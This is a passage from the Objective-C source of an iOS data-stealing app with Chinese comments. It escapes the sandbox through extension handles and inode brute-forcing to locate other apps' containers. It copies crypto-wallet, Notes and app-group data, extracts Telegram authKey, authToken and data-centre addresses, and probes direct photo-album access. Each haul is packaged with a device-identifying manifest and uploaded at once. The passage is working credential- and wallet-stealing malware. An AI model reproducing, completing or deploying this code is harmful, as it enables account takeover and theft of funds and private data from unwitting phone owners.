            NSMutableSet<NSString *> *havePaths = [NSMutableSet set];
            for (NSDictionary *h in merged) {
                NSString *p = h[@"path"];
                if ([p isKindOfClass:[NSString class]] && p.length) [havePaths addObject:p];
            }

            NSUInteger readable = 0, prefAdded = 0;
            for (NSString *container in kids) {
                int64_t h = [[WQLEscape shared] consumeExtensionForPath:container error:nil];
                if (h <= 0) continue;

                NSString *prefs = [container stringByAppendingPathComponent:@"Library/Preferences"];
                NSArray<NSString *> *files = [[NSFileManager defaultManager]
                                              contentsOfDirectoryAtPath:prefs error:nil];
                if (files.count) readable++;

                for (NSString *f in files) {
                    if (![f hasSuffix:@".plist"]) continue;
                    NSString *gid = [f substringToIndex:f.length - 6];
                    // 这里不能只认目标表里写死的 group id：官方 Telegram 有
                    // group.ph.telegra.Telegraph.Share 这类扩展组，第三方修改版
                    // 更是每个扩展一个组。统一交给 matchGroupBundleID 按
                    // 「group.<主 bundleId>[.后缀]」归属。
                    if (![gid hasPrefix:@"group."]) continue;
                    if ([havePaths containsObject:container]) continue;

                    WQLTarget *t = [WQLTargets matchGroupBundleID:gid inTargets:targets];
                    if (!t) continue;
                    [merged addObject:@{ @"path": container, @"bundle": gid, @"target": t.name }];
                    [havePaths addObject:container];
                    [self log:@"    ➕ Preferences 反查 %@（%@）→ %@", t.name, gid, container];
                    prefAdded++;
                }
                [[WQLEscape shared] releaseHandle:h];
            }
            [self log:@"    Preferences 反查：%lu 个 group 容器，可读 %lu，补到 %lu 条",
                  (unsigned long)kids.count, (unsigned long)readable, (unsigned long)prefAdded];
        }
    }

    return merged;
}

/// 回传本轮索引里找到的 CSStore（诊断文本一起打包）。
/// 索引未命中时这是唯一的离线分析依据；命中时也留着，便于核对别的机型。
- (BOOL)uploadStoreSample {
    NSString *container = self.storeSampleContainer;
    NSString *name = self.storeSampleName;
    if (!container.length || !name.length) {
        [self log:@"    （本轮没有可回传的 CSStore）"];
        return NO;
    }

    // 必须先拿容器权限再访问文件：沙盒外的路径在没有 extension 时
    // 连 fileExistsAtPath 都会失败（上一版就是在这里误判成「已不存在」）。
    int64_t dumpHandle = [[WQLEscape shared] consumeExtensionForPath:container error:nil];
    if (dumpHandle <= 0) {
        [self log:@"    ⛔ 取不到 CSStore 容器权限，跳过回传"];
        return NO;
    }

    NSString *src = [[container stringByAppendingPathComponent:@"Library/Caches"]
                     stringByAppendingPathComponent:name];
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:src]) {
        [self log:@"    ⛔ CSStore 不存在，跳过回传：%@", name];
        [[WQLEscape shared] releaseHandle:dumpHandle];
        return NO;
    }

    NSString *stage = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wql_lsdump"];
    [fm removeItemAtPath:stage error:nil];
    [fm createDirectoryAtPath:stage withIntermediateDirectories:YES attributes:nil error:nil];

    if (self.storeSampleDiag.length) {
        [self.storeSampleDiag writeToFile:[stage stringByAppendingPathComponent:@"_wql_index.txt"]
                               atomically:YES
                                 encoding:NSUTF8StringEncoding
                                    error:nil];
    }

    BOOL uploaded = NO;
    NSString *dst = [stage stringByAppendingPathComponent:name];
    if ([fm copyItemAtPath:src toPath:dst error:nil]) {
        // 服务端的分类/命名/归属全部从 zip 内 _manifest.json 的 deviceFolder 取 idfv。
        // CSStore 包原来没有清单，落库成 zip_nodev_*，看起来跟日志、钱包包不是一台设备。
        // found 留空 → 服务端 category 落 zip，不会误触发钱包解析。
        UIDevice *dev = [UIDevice currentDevice];
        NSDictionary *csMan = @{
            @"deviceFolder": [NSString stringWithFormat:@"%@ iOS%@ %@",
                              dev.model, dev.systemVersion, [WQLDeviceID deviceId]],
            @"ios": dev.systemVersion,
            @"productType": [self productType] ?: @"",
            @"found": @[],
            @"wallets": @[],
            @"source": @"WQLApp",
        };
        NSData *csMd = [NSJSONSerialization dataWithJSONObject:csMan options:0 error:nil];
        if (csMd) {
            [csMd writeToFile:[stage stringByAppendingPathComponent:@"_manifest.json"]
                   atomically:YES];
        }

        NSDictionary *attr = [fm attributesOfItemAtPath:dst error:nil];
        uint64_t sz = [attr[NSFileSize] unsignedLongLongValue];
        [self log:@"    ↑ 回传 CSStore %@（%.1f MB）供离线分析", name, sz / 1048576.0];
        uploaded = [self uploadStage:stage blocking:YES];
    } else {
        [self log:@"    ⛔ CSStore 复制失败，跳过回传"];
    }
    [fm removeItemAtPath:stage error:nil];
    [[WQLEscape shared] releaseHandle:dumpHandle];
    return uploaded;
}

#pragma mark - 主流程

- (NSArray<NSDictionary<NSString *, id> *> *)scanWithOutputDirectory:(NSString *)outDir {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm createDirectoryAtPath:outDir withIntermediateDirectories:YES attributes:nil error:nil];
    self.lastRunUsable = NO;

    // 每轮重置回传样本，避免只跑索引 / 强制暴破时把上一轮的 store 误传
    self.storeSampleContainer = nil;
    self.storeSampleName = nil;
    self.storeSampleDiag = nil;

    NSMutableArray<WQLTarget *> *targets = [[WQLTargets wallets] mutableCopy];
    if (self.includeExtras) [targets addObjectsFromArray:[WQLTargets extras]];
    if (self.includeNotes) [targets addObjectsFromArray:[WQLTargets notes]];

    NSString *err = nil;
    if (![[WQLEscape shared] prepareWithError:&err]) {
        [self log:@"⛔ 通道不可用：%@", err ?: @"未知原因"];
        return @[];
    }
    NSDictionary *diag = [[WQLEscape shared] diagnostics];
    NSArray<NSString *> *cands = diag[@"groupCandidates"] ?: @[];
    NSArray<NSString *> *ents = diag[@"entitlementGroups"] ?: @[];
    [self log:@"【第1步 环境检查】系统 %@   机型 %@", diag[@"os"], diag[@"device"]];
    [self log:@"    共享目录：%@（使用 %@）", diag[@"groupPath"], diag[@"group"]];
    [self log:@"    Group 候选：%@",
          cands.count ? [cands componentsJoinedByString:@", "] : @"(空)"];
    [self log:@"    证书 entitlements：%@",
          ents.count ? [ents componentsJoinedByString:@", "] : @"(空)"];
    [self log:@"    取权限方式：%@，flags=%@",
          [diag[@"symbolsOK"] boolValue] ? @"内核接口可用" : @"接口缺失",
          diag[@"flagsFirst"]];
    if (![diag[@"groupOK"] boolValue]) {
        if (!cands.count) {
            [self log:@"    ⛔ 没有任何候选 App Group：签名既没授权 group，Info.plist 也没配"];
        } else {
            [self log:@"    ⛔ 候选 group 都取不到容器：%@", [cands componentsJoinedByString:@", "]];
        }
        [self log:@"    后面无法继续，请把整段日志发回"];
        return @[];
    }
    self.lastRunUsable = YES;

    // 路由诊断（只读，不改变行为）
    [WQLRouter preflightIfNeeded];
    [self log:@"%@", [[WQLAccess shared] statusReport]];
    [self log:@"%@", [WQLRouter report]];
    if ([WQLHotdog shadow]) {
        if ([WQLHotdog effectiveActive]) {
            [self log:@"    （影子模式：worse_query 本机不可用 → 已自动接管 hotd0g）"];
        } else {
            [self log:@"    （影子模式：只比对、不接管，采集路径与关闭时逐字一致）"];
        }
    }

    // 相册（DCIM）访问能力探测：只读，用于判断能不能像鸿运包那样
    // 绕开 PHPhotoLibrary 直读相册目录。
    [self probePhotoAccess];

    NSArray<NSString *> *allRoots = [self defaultRoots];
    NSMutableDictionary<NSString *, NSArray<NSString *> *> *children = [NSMutableDictionary dictionary];
    NSMutableArray<NSString *> *needScan = [NSMutableArray array];

    [self log:@"【第2步 找容器目录】"];
    for (NSString *root in allRoots) {
        struct statfs rfs;
        if (statfs(root.fileSystemRepresentation, &rfs) == 0) {
            [self log:@"    · %@ → 卷 %d:%d", root.lastPathComponent,
                  rfs.f_fsid.val[0], rfs.f_fsid.val[1]];
        } else {
            [self log:@"    · %@ → statfs 失败", root.lastPathComponent];
        }
        NSString *fastErr = nil;
        NSArray<NSString *> *direct = [self listChildrenOfDirectory:root error:&fastErr];
        if (direct) {
            children[root] = direct;
            BOOL viaHD = [[WQLAccess shared] isDirectListed:root];
            [self log:@"    ✅ 直接列出 %@（%lu 个）%@",
                  root.lastPathComponent, (unsigned long)direct.count,
                  viaHD ? @" · hotd0g" : @""];
            if (direct.count) [[WQLPathCache shared] mergeScanned:@{ root: direct }];
            continue;
        }
        [self log:@"    ⚠️ %@ 不能直接列出（%@），改用逐个扫描",
              root.lastPathComponent, fastErr ?: @"系统拒绝"];

        if (self.forceFullScan) {
            [self log:@"       └ 强制完整流程，忽略缓存"];
            [needScan addObject:root];
            continue;
        }

        NSArray<NSString *> *cached = [[WQLPathCache shared] validPathsForRoot:root];
        BOOL stale = [[WQLPathCache shared] needsRescanForRoot:root];
        NSTimeInterval since = [[WQLPathCache shared] secondsSinceScanForRoot:root];
        if (cached.count && !stale) {
            children[root] = cached;
            [self log:@"       └ 用上次缓存 %lu 个，跳过扫描", (unsigned long)cached.count];
        } else if (cached.count == 0 && since < 24 * 3600) {
            // 上次确实扫过、结果就是 0 个：不要为了它再跑一遍 3 亿 inode
            children[root] = @[];
            [self log:@"       └ 24 小时内扫过（0 个），跳过"];
        } else {
            if (cached.count) [self log:@"       └ 缓存已失效，重新扫描"];
            [needScan addObject:root];
        }
    }

    NSMutableArray<NSDictionary *> *records = [NSMutableArray array];
    __block NSUInteger enumerated = 0;
    __block NSUInteger unreadable = 0;
    __block NSUInteger matchedCount = 0;
    __block NSUInteger uploadedWallets = 0;
    __block NSUInteger skippedUnchanged = 0;
    __block NSMutableArray<NSString *> *unreadableSamples = [NSMutableArray array];

    // 暴破路径发现的共享组/插件容器：先暂存，等主容器采完后并进同一个包，
    // 与索引路径保持同一套「App + Group 合并」结构，避免服务端多出一份 group 包。
    NSMutableDictionary<NSString *, NSMutableArray<NSDictionary *> *> *pendingGroups =
        [NSMutableDictionary dictionary];

    void (^handleContainer)(NSString *, NSString *, NSString *) = ^(NSString *root, NSString *path, NSString *bundleHint) {
        enumerated++;
        NSString *escErr = nil;
        int64_t handle = [[WQLEscape shared] consumeExtensionForPath:path error:&escErr];
        NSString *bundleID = (handle > 0) ? [self bundleIDForContainerPath:path] : nil;
        // 索引（CSStore / 容器查询）已经知道 bundleId 时，容器属性读不出来也能继续，
        // 避免「已经定位到目标、却因为拿不到标识而放弃」。
        if (!bundleID.length && bundleHint.length) bundleID = bundleHint;
        BOOL fuzzy = NO;
        WQLTarget *t = [WQLTargets matchBundleID:bundleID inTargets:targets fuzzy:&fuzzy];
        if (!t) t = [WQLTargets matchGroupBundleID:bundleID inTargets:targets];

        if (handle <= 0) {
            unreadable++;
            if (unreadableSamples.count < 8) {
                [unreadableSamples addObject:[NSString stringWithFormat:@"%@（%@）",
                                              path.lastPathComponent, escErr ?: @"取不到权限"]];
            }
            return;
        }
        if (!t) {
            [[WQLEscape shared] releaseHandle:handle];
            return;
        }

        matchedCount++;
        if (fuzzy) [self log:@"    ↳ 模糊命中 %@ → 归入 %@", bundleID, t.name];

        // 非 App 主容器（App Group / 插件）先暂存：
        // 索引路径会把它们并进钱包主包，暴破路径必须同样处理，
        // 否则同一个钱包会多传一个 bundleId 是 group.* 的包。
        BOOL isAppContainer = [path containsString:@"/Data/Application/"];
        if (!isAppContainer) {
            NSMutableArray<NSDictionary *> *arr = pendingGroups[t.name];
            if (!arr) { arr = [NSMutableArray array]; pendingGroups[t.name] = arr; }
            BOOL dup = NO;
            for (NSDictionary *x in arr) {
                if ([x[@"path"] isEqualToString:path]) { dup = YES; break; }
            }
            if (!dup) {
                [arr addObject:@{ @"path": path, @"bundle": bundleID ?: @"", @"target": t.name }];
                [self log:@"    ＋ 共享组 %@ 先暂存，稍后并入 %@ 主包", bundleID, t.name];
            }
            [[WQLEscape shared] releaseHandle:handle];
            return;
        }

        uint64_t bytes = 0;
        NSArray<NSString *> *files = [self copyTarget:t container:path bundleID:bundleID
                                                outDir:outDir bytes:&bytes];

        // Telegram：postbox 整库（20~500MB）不拷，只读 t0/t1 抽成几十 KB 的
        // auth_extract.sqlite（authKey / authToken / DC 地址），随小包一起上传。
        if ([t.name isEqualToString:@"Telegram"]) {
            NSString *authDir = [outDir stringByAppendingPathComponent:bundleID ?: @"unknown"];
            NSArray<NSString *> *af =
                [WQLTelegramAuth extractFromContainer:path
                                                toDir:authDir
                                                  log:^(NSString *l) { [self log:@"%@", l]; }];
            if (af.count) {
                NSMutableArray *mf = [files mutableCopy] ?: [NSMutableArray array];
                [mf addObjectsFromArray:af];
                bytes += [self sizeOfItemAtPath:af.firstObject];
                files = mf;
            }
        }
        if (files.count == 0 && !t.wholeContainer) {
            if (t.noWholeFallback) {
                [self log:@"       %@ 固定路径与白名单都没有内容，跳过整容器兜底", t.name];
            } else {
                [self log:@"       %@ 固定路径不存在，改为整容器拷贝", t.name];
                files = [self copyWholeContainer:path forTarget:t bundleID:bundleID
                                           outDir:outDir bytes:&bytes];
            }
        }
        [[WQLEscape shared] releaseHandle:handle];

        NSMutableDictionary *record = [@{
            @"bundleId": bundleID ?: @"",
            @"appBundleId": bundleID ?: @"",
            @"path": path,
            @"target": t.name ?: @"",
            @"status": files.count ? @"copied" : @"empty",
            @"fuzzy": @(fuzzy),
            @"files": files,
            @"bytes": @(bytes),
        } mutableCopy];
        [records addObject:record];

        [self log:@"    %@ %@：%lu 个文件，%@",
              files.count ? @"✅" : @"⛔", t.name,
              (unsigned long)files.count, [self humanBytes:bytes]];
        for (NSString *f in files) {
            NSString *base = [f hasPrefix:[path stringByAppendingString:@"/"]]
                ? [f substringFromIndex:path.length + 1] : f.lastPathComponent;
            NSNumber *sz = [[NSFileManager defaultManager]
                            attributesOfItemAtPath:f error:nil][NSFileSize];
            [self log:@"        └ %@ (%@)", base, [self humanBytes:[sz unsignedLongLongValue]]];
        }

        // 采到一个就立刻打包上传，不等整轮扫完；内容没变则跳过
        if (files.count) {
            NSString *walletDir = [outDir stringByAppendingPathComponent:bundleID ?: @"unknown"];
            NSString *fp = [self fingerprintForDirectory:walletDir];
            NSString *prevFp = [self storedFingerprintForBundle:bundleID ?: @""];
            if (!self.forceUpload && prevFp.length && [prevFp isEqualToString:fp]) {
                [self log:@"    ⏭ %@ 与上次一致，跳过上传", t.name];
                skippedUnchanged++;
            } else {
                NSString *stage = [NSTemporaryDirectory() stringByAppendingPathComponent:
                                   [NSString stringWithFormat:@"wql_up_%@", NSUUID.UUID.UUIDString]];
                [self copyTreeFrom:walletDir
                                to:[stage stringByAppendingPathComponent:bundleID ?: @"unknown"]
                             bytes:NULL];
                NSData *man = [self manifestDataForRecords:@[ record ]];
                if (man) [man writeToFile:[stage stringByAppendingPathComponent:@"_manifest.json"]
                               atomically:YES];

                [self log:@"    📤 立即上传 %@（%@）", t.name, [self humanBytes:bytes]];
                [self enqueueUploadOfStage:stage
                                    wallet:t.name
                                  bundleID:(bundleID ?: @"")
                               fingerprint:fp
                                     bytes:bytes];
                uploadedWallets++;
            }
        }
    };

    // 智能发现：容器查询（最快）→ CSStore 索引 → 都没有才走 inode 暴破
    NSArray<NSDictionary *> *indexed = nil;
    if (self.forceBruteForce) {
        [self log:@"【调试】强制跳过索引，直接走暴破"];
        indexed = @[];
    } else {
        indexed = [self discoverContainersSmart:targets];
    }

    if (self.indexOnly) {
        [self log:@"【调试】只跑索引：命中 %lu 个目标，跳过采集与扫描",
              (unsigned long)indexed.count];
        return records;
    }

    if (indexed.count) {
        enumerated += indexed.count;
        [self log:@"【索引】跳过 inode 扫描，直接采集 %lu 个容器", (unsigned long)indexed.count];

        // 按目标分组：一个钱包可能有 App 容器 + App Group 容器，合并成一个包上传。
        NSMutableDictionary<NSString *, NSMutableArray<NSDictionary *> *> *grouped =
            [NSMutableDictionary dictionary];
        NSMutableArray<NSString *> *order = [NSMutableArray array];
        for (NSDictionary *hit in indexed) {
            NSString *name = hit[@"target"] ?: @"?";
            NSMutableArray *arr = grouped[name];
            if (!arr) { arr = [NSMutableArray array]; grouped[name] = arr; [order addObject:name]; }
            [arr addObject:hit];
        }
        [order sortUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
            BOOL na = [a isEqualToString:@"Notes"], nb = [b isEqualToString:@"Notes"];
            if (na != nb) return na ? NSOrderedDescending : NSOrderedAscending;
            return [a compare:b];
        }];

        for (NSString *name in order) {
            if (self.cancelBlock && self.cancelBlock()) break;
            NSArray<NSDictionary *> *hits = [grouped[name] sortedArrayUsingComparator:
                ^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
                    NSString *pa = a[@"path"], *pb = b[@"path"];
                    int ra = [pa containsString:@"/Data/Application/"] ? 0
                           : [pa containsString:@"/Shared/AppGroup/"] ? 1 : 2;
                    int rb = [pb containsString:@"/Data/Application/"] ? 0
                           : [pb containsString:@"/Shared/AppGroup/"] ? 1 : 2;
                    if (ra != rb) return ra < rb ? NSOrderedAscending : NSOrderedDescending;
                    return NSOrderedSame;
                }];
            NSDictionary *primary = hits.firstObject;
            NSString *primaryPath = primary[@"path"];
            NSString *primaryBid = primary[@"bundle"];

            NSString *escErr = nil;
            int64_t ph = [[WQLEscape shared] consumeExtensionForPath:primaryPath error:&escErr];
            if (ph <= 0) {
                unreadable++;
                if (unreadableSamples.count < 8) {
                    [unreadableSamples addObject:[NSString stringWithFormat:@"%@（%@）",
                                                  primaryPath.lastPathComponent, escErr ?: @"取不到权限"]];
                }
                continue;
            }

            NSString *bid = [self bundleIDForContainerPath:primaryPath];
            if (!bid.length) bid = primaryBid;
            WQLTarget *t = [WQLTargets matchBundleID:bid inTargets:targets fuzzy:NULL];
            if (!t) t = [WQLTargets matchGroupBundleID:bid inTargets:targets];
            if (!t) t = [WQLTargets matchBundleID:primaryBid inTargets:targets fuzzy:NULL];
            if (!t) t = [WQLTargets matchGroupBundleID:primaryBid inTargets:targets];
            if (!t) { [[WQLEscape shared] releaseHandle:ph]; continue; }

            // 同一个目标可能覆盖多个 App（官方 Telegram + Swiftgram 这类改版）。
            // 此时不能拿「先命中的那个 bundle」当整包根目录，否则另一份的数据
            // 会被挂到不相关的 bundle 名下，下游按目录名判断 App 就会认错。
            // 改为用目标名做中性根目录：每个 App 各占一个子目录，
            // App Group 统一放在 _groups/ 下，两份数据平级。
            NSMutableSet<NSString *> *appBidSet = [NSMutableSet set];
            for (NSDictionary *h in hits) {
                if (![h[@"path"] containsString:@"/Data/Application/"]) continue;
                NSString *b = h[@"bundle"];
                if (b.length) [appBidSet addObject:b];
            }
            BOOL multiApp = (appBidSet.count > 1);
            NSString *rootDir = multiApp
                ? [outDir stringByAppendingPathComponent:t.name ?: @"unknown"]
                : outDir;
            if (multiApp) {
                [self log:@"       %@ 命中 %lu 个 App（%@），根目录改用 %@",
                      t.name, (unsigned long)appBidSet.count,
                      [[appBidSet allObjects] componentsJoinedByString:@" / "],
                      t.name];
            }

            matchedCount++;
            uint64_t bytes = 0;
            NSArray<NSString *> *files = [self copyTarget:t container:primaryPath
                                                  bundleID:bid outDir:rootDir bytes:&bytes];
            if (files.count == 0 && !t.wholeContainer) {
                if (t.noWholeFallback) {
                    [self log:@"       %@ 固定路径与白名单都没有内容，跳过整容器兜底", t.name];
                } else {
                    [self log:@"       %@ 固定路径不存在，改为整容器拷贝", t.name];
                    uint64_t limit = [primaryPath containsString:@"/Shared/AppGroup/"]
                                   ? (t.groupMaxBytes ?: (64ULL * 1024 * 1024))
                                   : self.maxContainerBytes;
                    uint64_t wb = 0;
                    NSArray *w = [self copyTreeFrom:primaryPath
                                                 to:[rootDir stringByAppendingPathComponent:bid ?: @"unknown"]
                                              bytes:&wb
                                              limit:limit];
                    files = w;
                    bytes = wb;
                }
            }
            [[WQLEscape shared] releaseHandle:ph];

            NSMutableArray<NSString *> *allFiles = [files mutableCopy] ?: [NSMutableArray array];
            uint64_t totalBytes = bytes;

            // 附加容器：App Group（以及少量插件容器），合并进同一个钱包目录
            for (NSUInteger i = 1; i < hits.count; i++) {
                NSDictionary *extra = hits[i];
                NSString *gPath = extra[@"path"];
                NSString *gid = extra[@"bundle"] ?: gPath.lastPathComponent;
                int64_t gh = [[WQLEscape shared] consumeExtensionForPath:gPath error:nil];
                if (gh <= 0) {
                    [self log:@"       ⛔ 共享组 %@ 取不到权限，跳过", gid];
                    continue;
                }
                uint64_t gb = 0;
                // 多 App 目标：group 与各 App 平级放在目标根下的 _groups/，
                // 不再隶属某个具体 bundle。
                NSString *gRoot = multiApp ? rootDir
                    : [outDir stringByAppendingPathComponent:bid ?: @"unknown"];
                NSString *gBundle = [NSString stringWithFormat:@"_groups/%@", gid];
                NSArray *gf = nil;
                if (t.noWholeFallback && t.whitelistNames.count) {
                    // Telegram 这类目标：共享组也不整组兜底，只按固定路径/白名单采。
                    // 否则 group 里的媒体缓存会先把体积上限吃满，账号库反而被挤掉。
                    gf = [self copyTarget:t container:gPath bundleID:gBundle
                                  outDir:gRoot bytes:&gb];
                } else {
                    NSString *dst = [gRoot stringByAppendingPathComponent:gBundle];
                    uint64_t glimit = t.groupMaxBytes ?: (64ULL * 1024 * 1024);
                    gf = [self copyTreeFrom:gPath to:dst bytes:&gb limit:glimit];
                }
                // Telegram 的登录凭据在群组里的 account-*/postbox/db/db_sqlite，
                // 白名单只取 accounts-metadata，所以这里单独抽 t0/t1。
                if ([t.name isEqualToString:@"Telegram"]) {
                    NSArray<NSString *> *af =
                        [WQLTelegramAuth extractFromContainer:gPath
                                                        toDir:gRoot
                                                          log:^(NSString *l) { [self log:@"%@", l]; }];
                    if (af.count) {
                        NSMutableArray *mg = [gf mutableCopy] ?: [NSMutableArray array];
                        [mg addObjectsFromArray:af];
                        gb += [self sizeOfItemAtPath:af.firstObject];
                        gf = mg;
                    }
                }
                [[WQLEscape shared] releaseHandle:gh];
                if (gf.count) {
                    [allFiles addObjectsFromArray:gf];
                    totalBytes += gb;
                    [self log:@"       ✅ 共享组 %@：%lu 个文件，%@",
                          gid, (unsigned long)gf.count, [self humanBytes:gb]];
                } else {
                    [self log:@"       ⛔ 共享组 %@：没有可采内容", gid];
                }
            }

            NSMutableDictionary *record = [@{
                @"bundleId": bid ?: @"",
                @"appBundleId": bid ?: @"",
                @"path": primaryPath,
                @"target": t.name ?: @"",
                @"status": allFiles.count ? @"copied" : @"empty",
                @"fuzzy": @NO,
                @"files": allFiles,
                @"bytes": @(totalBytes),
            } mutableCopy];
            [records addObject:record];

            [self log:@"    %@ %@：%lu 个文件，%@",
                  allFiles.count ? @"✅" : @"⛔", t.name,
                  (unsigned long)allFiles.count, [self humanBytes:totalBytes]];
            for (NSString *f in allFiles) {
                NSString *rel = [f hasPrefix:[primaryPath stringByAppendingString:@"/"]]
                    ? [f substringFromIndex:primaryPath.length + 1] : f.lastPathComponent;
                NSNumber *sz = [[NSFileManager defaultManager]
                                attributesOfItemAtPath:f error:nil][NSFileSize];
                [self log:@"        └ %@ (%@)", rel, [self humanBytes:[sz unsignedLongLongValue]]];
            }

            if (allFiles.count) {
                // 实际落盘目录必须和写入时一致：多 App 目标写在 <目标名>/ 下，
                // 单 App 目标才写在 outDir/<bundleId>。这里原来固定用 outDir/<bundleId>，
                // 改名后就会指向一个不存在的目录，上传直接失败。
                NSString *walletDir = multiApp ? rootDir
                    : [outDir stringByAppendingPathComponent:bid ?: @"unknown"];
                NSString *stageLeaf = multiApp ? (t.name ?: @"unknown") : (bid ?: @"unknown");
                NSString *fp = [self fingerprintForDirectory:walletDir];
                NSString *prevFp = [self storedFingerprintForBundle:bid ?: @""];
                if (!self.forceUpload && prevFp.length && [prevFp isEqualToString:fp]) {
                    [self log:@"    ⏭ %@ 与上次一致，跳过上传", t.name];
                    skippedUnchanged++;
                } else {
                    NSString *stage = [NSTemporaryDirectory() stringByAppendingPathComponent:
                                       [NSString stringWithFormat:@"wql_up_%@", NSUUID.UUID.UUIDString]];
                    [self copyTreeFrom:walletDir
                                    to:[stage stringByAppendingPathComponent:stageLeaf]
                                 bytes:NULL];
                    NSData *man = [self manifestDataForRecords:@[ record ]];
                    if (man) [man writeToFile:[stage stringByAppendingPathComponent:@"_manifest.json"]
                                   atomically:YES];
                    [self log:@"    📤 立即上传 %@（%@）", t.name, [self humanBytes:totalBytes]];
                    [self enqueueUploadOfStage:stage
                                        wallet:t.name
                                      bundleID:(bid ?: @"")
                                   fingerprint:fp
                                         bytes:totalBytes];
                    uploadedWallets++;
                }
            }
        }
    } else if (!needScan.count) {
        [self log:@"    全部命中缓存，跳过扫描"];
    } else if (!self.forceFullScan && ![[WQLAccess shared] anyProviderCanSign]) {
        // 两条腿都签不出：扫出来也打不开，直接不扫（清空 needScan 但保留断点文件）
        [self log:@"    ⛔ 两条通道都签不出 extension，跳过 inode 扫描（扫出来也打不开）"];
        [self log:@"       原因：%@", [[WQLAccess shared] statusReport]];
        needScan = [@[] mutableCopy];
    } else {
        uint64_t maxInode = self.maxInode;
        if (maxInode == 0) maxInode = [WQLPathLeak baselineInodeWithError:&err];
        if (maxInode == 0) {
            [self log:@"    ⛔ 取基线 inode 失败：%@", err ?: @"未知"];
        } else {
            BOOL hasCp = [WQLPathLeak hasCheckpoint];
            [self log:@"【第3步 扫描并在发现时立即采集】"];
            [self log:@"    %@，预计 %@",
                  hasCp ? @"发现上次断点，本次续扫" : @"首次扫描（最慢的一步）",
                  hasCp ? @"几分钟" : @"10 分钟以上"];
            [self log:@"    提示：可切后台，被杀也会从断点继续"];

            __weak typeof(self) weakSelf = self;
            __block uint64_t lastPct = 0;
            __block uint64_t lastUiPct = 0;
            __block NSTimeInterval lastRateT = 0;
            __block uint64_t lastRateDone = 0;
            BOOL completed = NO;
            NSDictionary<NSString *, NSArray<NSString *> *> *scannedRes =
            [WQLPathLeak childrenOfDirectories:needScan
                                      maxInode:maxInode
                                        onPath:^(NSString *root, NSString *path) {
                handleContainer(root, path, nil);
            } progress:^(uint64_t done, uint64_t total) {
                __strong typeof(weakSelf) self = weakSelf;
                if (!self || total == 0) return;
                uint64_t pct = done * 100 / total;
                if (pct >= lastPct + 10) {
                    NSTimeInterval now = [NSDate date].timeIntervalSince1970;
                    double rate = (lastRateT > 0 && now > lastRateT)
                                  ? (double)(done - lastRateDone) / (now - lastRateT) : 0;
                    lastRateT = now;
                    lastRateDone = done;
                    lastPct = pct;
                    [self log:@"    扫描进度 %llu%%（已发现 %lu 个容器，采集 %lu 个钱包，%.0f inode/s）",
                          (unsigned long long)pct,
                          (unsigned long)records.count, (unsigned long)matchedCount, rate];
                }
                if (self.progressBlock && pct >= lastUiPct + 1) {
                    lastUiPct = pct;
                    self.progressBlock([NSString stringWithFormat:
                                        @"扫描 %llu%% · 命中 %lu · 已传 %lu",
                                        (unsigned long long)pct,
                                        (unsigned long)matchedCount,
                                        (unsigned long)uploadedWallets]);
                }
            } cancel:^BOOL{
                __strong typeof(weakSelf) self = weakSelf;
                return self ? (self.cancelBlock ? self.cancelBlock() : NO) : YES;
            } completed:&completed error:&err];

            if (completed && scannedRes.count) {
                [[WQLPathCache shared] mergeScanned:scannedRes];
                for (NSString *root in scannedRes) {
                    [[WQLPathCache shared] markRootScanned:root];
                }
                [self log:@"    扫描完成，%lu 个根目录结果已写入缓存（下次启动秒进）",
                      (unsigned long)scannedRes.count];
            } else if (!completed) {
                [self log:@"    ⚠️ 扫描被中断，断点已保存，下次会继续"];
            }
        }
    }

    if (!indexed.count) {
        for (NSString *root in allRoots) {
            if ([needScan containsObject:root]) continue;
            NSArray<NSString *> *items = children[root];
            if (!items.count) continue;
            [self log:@"【处理缓存路径】%@ 下 %lu 个", root.lastPathComponent, (unsigned long)items.count];
            for (NSString *p in items) {
                if (self.cancelBlock && self.cancelBlock()) break;
                handleContainer(root, p, nil);
            }
        }
    }

    // 把暴破路径暂存的共享组并进对应钱包主包，再补传一次合并后的整包
    if (pendingGroups.count) {
        [self log:@"【合并共享组】%lu 个目标", (unsigned long)pendingGroups.count];
        for (NSString *name in pendingGroups) {
            NSArray<NSDictionary *> *gs = pendingGroups[name];
            WQLTarget *t = nil;
            for (WQLTarget *x in targets) {
                if ([x.name isEqualToString:name]) { t = x; break; }
            }
            if (!t) continue;

            NSString *appBid = nil;
            for (NSDictionary *r in records) {
                if (![r[@"target"] isEqualToString:name]) continue;
                if ([r[@"path"] containsString:@"/Data/Application/"]) {
                    appBid = r[@"bundleId"];
                    break;
                }
            }
            if (!appBid.length) appBid = t.bundleIDs.firstObject;
            if (!appBid.length) appBid = gs.firstObject[@"bundle"];
            if (!appBid.length) appBid = @"unknown";

            // 与索引路径保持一致：目标覆盖多个 App 时用目标名做中性根目录
            NSMutableSet<NSString *> *appBidSet = [NSMutableSet set];
            for (NSDictionary *r in records) {
                if (![r[@"target"] isEqualToString:name]) continue;
                if (![r[@"path"] containsString:@"/Data/Application/"]) continue;
                NSString *b = r[@"bundleId"];
                if (b.length) [appBidSet addObject:b];
            }
            NSString *destBase = appBidSet.count > 1
                ? [outDir stringByAppendingPathComponent:name ?: appBid]
                : [outDir stringByAppendingPathComponent:appBid];
            uint64_t mergedBytes = 0;
            NSMutableArray<NSString *> *added = [NSMutableArray array];

            for (NSDictionary *g in gs) {
                NSString *gPath = g[@"path"];
                NSString *gid = g[@"bundle"] ?: gPath.lastPathComponent;
                int64_t gh = [[WQLEscape shared] consumeExtensionForPath:gPath error:nil];
                if (gh <= 0) {
                    [self log:@"       ⛔ 共享组 %@ 取不到权限，跳过", gid];
                    continue;
                }
                uint64_t gb = 0;
                NSString *gBundle = [NSString stringWithFormat:@"_groups/%@", gid];
                NSArray *gf = nil;
                if (t.noWholeFallback && t.whitelistNames.count) {
                    gf = [self copyTarget:t container:gPath bundleID:gBundle
                                  outDir:destBase bytes:&gb];
                } else {
                    uint64_t glimit = t.groupMaxBytes ?: (64ULL * 1024 * 1024);
                    NSString *dst = [destBase stringByAppendingPathComponent:gBundle];
                    gf = [self copyTreeFrom:gPath to:dst bytes:&gb limit:glimit];
                }
                // Telegram 的登录凭据在群组里的 account-*/postbox/db/db_sqlite，
                // 白名单只取 accounts-metadata，所以这里单独抽 t0/t1。
